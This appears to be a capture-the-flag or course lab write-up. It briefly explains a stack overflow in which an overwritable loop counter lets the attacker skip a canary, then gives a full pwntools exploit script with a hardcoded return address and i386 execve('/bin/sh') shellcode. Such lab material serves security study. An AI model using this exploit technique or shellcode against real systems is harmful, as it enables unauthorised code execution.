## Description
So we have a buffer overflow when `start` calls `read(STDIN, &buf+counter, 1)`. Even though there is a canary, since we are able to overwrite the counter during the overflow, we can just skip over the canary by writing the correct offset byte when our overflow reaches the counter. Then, we are writing past the canary, so we can just overwrite the return address with a pointer to our shellcode in argv. 

## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/assassination/target'


payload = 256*b"A"
payload += b'\x0b' # overwrite the counter so we skip the canary
payload += b'BBBB' # ebp value
payload += p32(0xffffdfa7) # ret value (shellcode in argv[1])

pad = b'\x90'*32
shellcode = asm('''
/* execve(path='/bin///sh', argv=['sh'], envp=0) */
/* push '/bin///sh\x00' */
push 0x68
push 0x732f2f2f
push 0x6e69622f
mov ebx, esp
/* push argument array ['sh\x00'] */
/* push 'sh\x00\x00' */
push 0x1010101
xor dword ptr [esp], 0x1016972
xor ecx, ecx
push ecx /* null terminate */
push 4
pop ecx
add ecx, esp
push ecx /* 'sh\x00' */
mov ecx, esp
xor edx, edx
/* call execve() */
push 0x4b /* 0xb */
pop eax
xor eax, 0x40
int 0x80
''') 
arguments = [pad + shellcode]
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
init-pwndbg
b *main
c
b *start+97
c
'''

if '-d' in sys.argv: 
    p = gdb.debug(argv, env={}, gdbscript=gdbscript)
else: 
    p = process(argv, env={})

# send the payload here
p.sendline(payload)
p.interactive()
```
